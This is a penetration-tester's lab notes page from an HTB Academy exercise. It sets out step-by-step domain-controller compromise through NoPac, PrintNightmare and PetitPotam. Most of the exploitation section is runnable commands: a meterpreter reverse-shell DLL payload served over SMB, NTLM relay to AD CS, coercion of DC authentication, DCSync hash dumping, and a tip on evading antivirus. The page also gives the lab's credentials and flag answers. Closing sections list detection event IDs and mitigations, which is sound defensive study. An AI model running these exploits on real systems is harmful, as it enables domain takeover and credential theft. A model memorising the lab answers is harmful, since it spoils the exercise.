# Bleeding Edge Vulnerabilities — Active Directory Domain Compromise
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You need to achieve rapid Domain Controller compromise and full domain control, leveraging recently disclosed, high-impact vulnerabilities that organizations frequently fail to patch in a timely manner.
>
> **FLOW:** ENUMERATE VULNERABILITIES → SELECT EXPLOIT (NoPac / PrintNightmare / PetitPotam) → EXECUTE → EXTRACT CREDENTIALS / GAIN SHELL → CLEANUP
>
> **PRIMARY CHECKS:** `scanner.py` (NoPac) → `rpcdump.py` (Print Spooler) → AD CS Web Enrollment accessibility (PetitPotam)
>
> **GOAL:** Bypass traditional privilege escalation boundaries by exploiting fundamental flaws in SAM, the Print Spooler, or MS-EFSRPC, transforming standard domain user or unauthenticated access into `NT AUTHORITY\SYSTEM` on the Domain Controller.

---

## 🎯 OBJECTIVE

Execute advanced, bleeding-edge Active Directory attacks to compromise the Domain Controller. This manual details the tactical deployment of **NoPac (SamAccountName Spoofing)**, **PrintNightmare**, and **PetitPotam (MS-EFSRPC)**, providing the exact workflows, tooling, and OPSEC considerations required to achieve enterprise-owned status from minimal initial footholds.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# 1. Scan for NoPac Vulnerability
sudo python3 scanner.py inlanefreight.local/forend:Klmcargo2 -dc-ip 172.16.5.5 -use-ldap

# 2. Enumerate Print Spooler Protocols
rpcdump.py @172.16.5.5 | egrep 'MS-RPRN|MS-PAR'
```

## Manual

### Environment Prerequisite Checks
- **NoPac:** Verify `ms-DS-MachineAccountQuota` > 0 (Default: 10). Requires standard domain user credentials.
- **PrintNightmare:** Verify Print Spooler service is running (Default on Windows). Requires standard domain user credentials. *Note: Requires cube0x0's modified Impacket.*
- **PetitPotam:** Verify Active Directory Certificate Services (AD CS) Web Enrollment is accessible (e.g., `http://<CA>/certsrv`). Requires **zero** credentials (unauthenticated).

> [!CHECK]  
> **Vulnerability Indicators:**
> - **NoPac:** Successful TGT retrieval with PAC during scan indicates vulnerable Kerberos implementation.
> - **PrintNightmare:** `MS-RPRN` or `MS-PAR` protocols exposed via RPC.
> - **PetitPotam:** HTTP 200 OK response from CA Web Enrollment when relaying NTLM.

---

# 🧭 02 — DECISION TREE

```text
                     INITIAL ACCESS TO AD NETWORK
                          │
                          ▼
                 Do you have valid domain credentials?
                    │           │
                   NO           YES
                    │           │
                    ▼           ▼
              Is AD CS Web   Check ms-DS-MachineAccountQuota 
              Enrollment     and Print Spooler status
              accessible?          │
                    │              │
                   YES             ▼
                    │        ┌─────┴─────┐
                    ▼        ▼           ▼
              PETITPOTAM   NoPac      PrintNightmare
              (Unauth)    (SAM/Kerberos) (Spooler RCE)
                    │        │           │
                    ▼        ▼           ▼
              Relay NTLM   Forge TGT    Load Malicious
              to CA Web    → S4U2Self   DLL via SMB
              Enrollment   → DCSync     → SYSTEM Shell
                    │        │           │
                    └────┬───┴─────┬─────┘
                         ▼         ▼
                   Obtain DC Certificate  OR  Direct SYSTEM Access
                         │
                         ▼
                   PKINIT TGT Request → DCSync
                         │
                         ▼
                   COMPLETE DOMAIN COMPROMISE
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — NoPac (SamAccountName Spoofing)

> [!WHEN]  
> You have standard domain user credentials, the machine account quota is > 0, and the DC is vulnerable to CVE-2021-42278 / CVE-2021-42287.

### EXPLOIT — Interactive Shell
```bash
# Obtain SYSTEM shell on Domain Controller
sudo python3 noPac.py INLANEFREIGHT.LOCAL/forend:Klmcargo2 \
  -dc-ip 172.16.5.5 -dc-host ACADEMY-EA-DC01 -shell \
  --impersonate administrator -use-ldap
```

### EXPLOIT — DCSync (Stealthier)
```bash
# Extract administrator hash without spawning an interactive shell
sudo python3 noPac.py INLANEFREIGHT.LOCAL/forend:Klmcargo2 \
  -dc-ip 172.16.5.5 -dc-host ACADEMY-EA-DC01 \
  --impersonate administrator -use-ldap -dump -just-dc-user INLANEFREIGHT/administrator
```
> [!WARNING]  
> **OPSEC Note:** NoPac creates a temporary machine account, renames it to match the DC, and creates temporary services (`BTOBTO`, `BTOBO`) and batch files (`execute.bat`). The script attempts to clean these up, but failures may leave artifacts.

---

## Attack Vector 2 — PrintNightmare

> [!WHEN]  
> You have standard domain user credentials and the target DC has the Print Spooler service running. *Requires cube0x0's modified Impacket.*

### EXPLOIT
```bash
# 1. Generate malicious DLL payload
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=172.16.5.225 LPORT=8080 -f dll > backupscript.dll

# 2. Host payload on anonymous SMB share
sudo smbserver.py -smb2support CompData /path/to/backupscript.dll

# 3. Start Metasploit Handler
msfconsole -x "use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 172.16.5.225; set LPORT 8080; run"

# 4. Execute Exploit
sudo python3 CVE-2021-1675.py inlanefreight.local/forend:Klmcargo2@172.16.5.5 '\\172.16.5.225\CompData\backupscript.dll'
```
> [!WARNING]  
> **Defender Evasion:** Windows Defender aggressively flags the `BTOBTO` service creation and the specific MSPSEexecCommand behavior. Use custom payloads, alternative encoders, or living-off-the-land post-exploitation techniques if AV is active.

---

## Attack Vector 3 — PetitPotam (MS-EFSRPC)

> [!WHEN]  
> You have **no credentials**, but AD CS Web Enrollment is exposed and accessible over the network.

### EXPLOIT
```bash
# 1. Start NTLM Relay targeting AD CS Web Enrollment
sudo ntlmrelayx.py -debug -smb2support \
  --target http://ACADEMY-EA-CA01.INLANEFREIGHT.LOCAL/certsrv/certfnsh.asp \
  --adcs --template DomainController

# 2. Coerce DC Authentication (Unauthenticated)
python3 PetitPotam.py 172.16.5.225 172.16.5.5

# 3. Convert Base64 Certificate to TGT (Run on attacker machine after relay succeeds)
python3 /opt/PKINITtools/gettgtpkinit.py INLANEFREIGHT.LOCAL/ACADEMY-EA-DC01\$ \
  -pfx-base64 <BASE64_CERT_FROM_RELAY_OUTPUT> dc01.ccache

# 4. Set Environment and DCSync
export KRB5CCNAME=dc01.ccache
secretsdump.py -just-dc-user INLANEFREIGHT/administrator -k -no-pass "ACADEMY-EA-DC01$"@ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL
```

### ALTERNATIVE: Direct Hash Extraction
```bash
# Extract NT hash using U2U and PAC decryption (using AS-REP key from gettgtpkinit output)
python3 /opt/PKINITtools/getnthash.py -key <AS-REP_KEY> INLANEFREIGHT.LOCAL/ACADEMY-EA-DC01$

# Use extracted hash for standard DCSync
secretsdump.py -just-dc-user INLANEFREIGHT/administrator "ACADEMY-EA-DC01$"@172.16.5.5 \
  -hashes aad3c435b514a4eeaad3b435b51404fe:<EXTRACTED_NT_HASH>
```

---

# 🧪 04 — VERIFICATION (HTB Academy Lab Context)

### Lab Question 1: "Which two CVEs indicate NoPac.py may work? (Format: ####-#####&####-#####)"
> [!SUCCESS]  
> **Answer:** `2021-42278&2021-42287`

### Lab Question 2: "Apply what was taught to gain a shell on DC01. Submit the contents of flag.txt located in the DailyTasks directory on the Administrator's desktop."
```bash
# 1. SSH to Attack Host
ssh htb-student@172.16.5.25

# 2. Scan and Exploit
cd /opt/noPac
sudo python3 scanner.py inlanefreight.local/forend:Klmcargo2 -dc-ip 172.16.5.5 -use-ldap
sudo python3 noPac.py INLANEFREIGHT.LOCAL/forend:Klmcargo2 -dc-ip 172.16.5.5 -dc-host ACADEMY-EA-DC01 -shell --impersonate administrator -use-ldap

# 3. Retrieve Flag from Semi-Interactive Shell
C:\Windows\system32> type C:\Users\Administrator\Desktop\DailyTasks\flag.txt
```
> [!SUCCESS]  
> **Answer:** `D0ntSl@ckonN0P@c!`

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Bleeding edge exploits leave distinct artifacts. NoPac leaves machine accounts if deletion fails; PrintNightmare leaves malicious services; PetitPotam generates certificate requests.

### Cleanup Procedures
```bash
# 1. NoPac: Manually delete the machine account if the script failed
net computer \\<MACHINE_NAME>$ /delete  # (Requires DA rights, or use powermad)

# 2. PrintNightmare: Remove the malicious print driver and service
sc delete BTOBTO
sc delete BTOBO

# 3. PetitPotam: Revoke the issued certificate in the CA Management Console
# (Requires manual intervention or certutil on the CA)

# 4. Clear local ticket caches
unset KRB5CCNAME
rm -f *.ccache
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
BLEEDING EDGE EXPLOITATION WORKFLOW
│
├── 1. RECONNAISSANCE
│    ├── Check Machine Quota (NoPac)
│    ├── Check RPC Print Protocols (PrintNightmare)
│    └── Check AD CS Web Enrollment (PetitPotam)
│
├── 2. SELECT VECTOR
│    ├── Unauthenticated + AD CS → PetitPotam
│    ├── Standard User + Quota > 0 → NoPac
│    └── Standard User + Spooler → PrintNightmare
│
├── 3. EXECUTE
│    ├── NoPac: Create → Rename → TGT → Reset → S4U2Self → Shell/DCSync
│    ├── PrintNightmare: Host DLL → Exploit → Meterpreter
│    └── PetitPotam: ntlmrelayx → PetitPotam.py → gettgtpkinit → secretsdump
│
└── 4. POST-EXPLOITATION
     └── Dump NTDS.dit → Clean artifacts → Report critical risk
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **NoPac Scan** | `sudo python3 scanner.py domain/user:pass -dc-ip 172.16.5.25 -use-ldap` |
| **NoPac Shell** | `sudo python3 noPac.py domain/user:pass -dc-ip 172.16.5.25 -dc-host ACADEMY-EA-DC01 -shell --impersonate admin -use-ldap` |
| **NoPac DCSync** | `sudo python3 noPac.py ... -dump -just-dc-user domain/admin` |
| **Print Spooler Check** | `rpcdump.py @172.16.5.25 \| egrep 'MS-RPRN\|MS-PAR'` |
| **PrintNightmare Exec** | `sudo python3 CVE-2021-1675.py domain/user:pass@172.16.5.25 '\\172.16.5.200\Share\payload.dll'` |
| **PetitPotam Relay** | `sudo ntlmrelayx.py -smb2support --target http://<CA>/certsrv/certfnsh.asp --adcs --template DomainController` |
| **PetitPotam Coerce** | `python3 PetitPotam.py 172.16.5.200 172.16.5.5` |
| **PKINIT TGT Request** | `python3 gettgtpkinit.py domain/DC$ -pfx-base64 <CERT> dc.ccache` |
| **DCSync with Cert** | `export KRB5CCNAME=dc.ccache && secretsdump.py -k -no-pass "DC$"@ACADEMY-EA-DC01` |
| **Get NT Hash from Cert**| `python3 getnthash.py -key <AS-REP_KEY> domain/DC$` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **NoPac** | Event ID 4741 (Computer Account Created) followed by Event ID 4781 (Name Change) to match a DC name. | Set `ms-DS-MachineAccountQuota` to `0`. Monitor for rapid computer account creation/deletion. Patch CVE-2021-42278/42287. |
| **PrintNightmare** | Event ID 4697 (Service Installed) for unknown print services. Event ID 4769 (Kerberos TGS) for print spooler anomalies. | Disable Print Spooler service on all non-print servers via GPO. Restrict driver installation to Administrators. |
| **PetitPotam** | Event ID 4624 (Logon Type 3) from DC to CA. Event ID 4886/4887 (Certificate Request) for computer accounts. | Enable **Extended Protection for Authentication** on AD CS. Enforce SMB Signing. Disable NTLM on DCs. Patch CVE-2021-36942. |
| **PKINIT Abuse** | Event ID 4768 (Kerberos TGT Request) with Certificate Mapping for computer accounts. | Enforce Strong Certificate Mapping (KB5014754). Monitor for TGT requests using computer certificates. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the software is new."**
> 
> The vulnerability is **the gap between vulnerability disclosure and enterprise patch deployment, combined with default configurations (like MachineAccountQuota=10 or enabled Print Spoolers) that turn theoretical flaws into immediate, unauthenticated, or low-privilege domain compromise vectors.**

> [!TLDR]  
> **1. Identify the weakest link (Quota, Spooler, or AD CS) → 2. Deploy the corresponding exploit (NoPac, PrintNightmare, or PetitPotam) → 3. Extract credentials or gain SYSTEM shell → 4. Clean up artifacts.**

> [!WARNING]  
> **These exploits are highly destructive and noisy.** NoPac manipulates core AD objects; PrintNightmare crashes the spooler and triggers AV; PetitPotam generates cross-host authentication flows. Always verify the Rules of Engagement (RoE) before executing bleeding-edge exploits in production environments, as they carry a high risk of service disruption and immediate SOC escalation.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

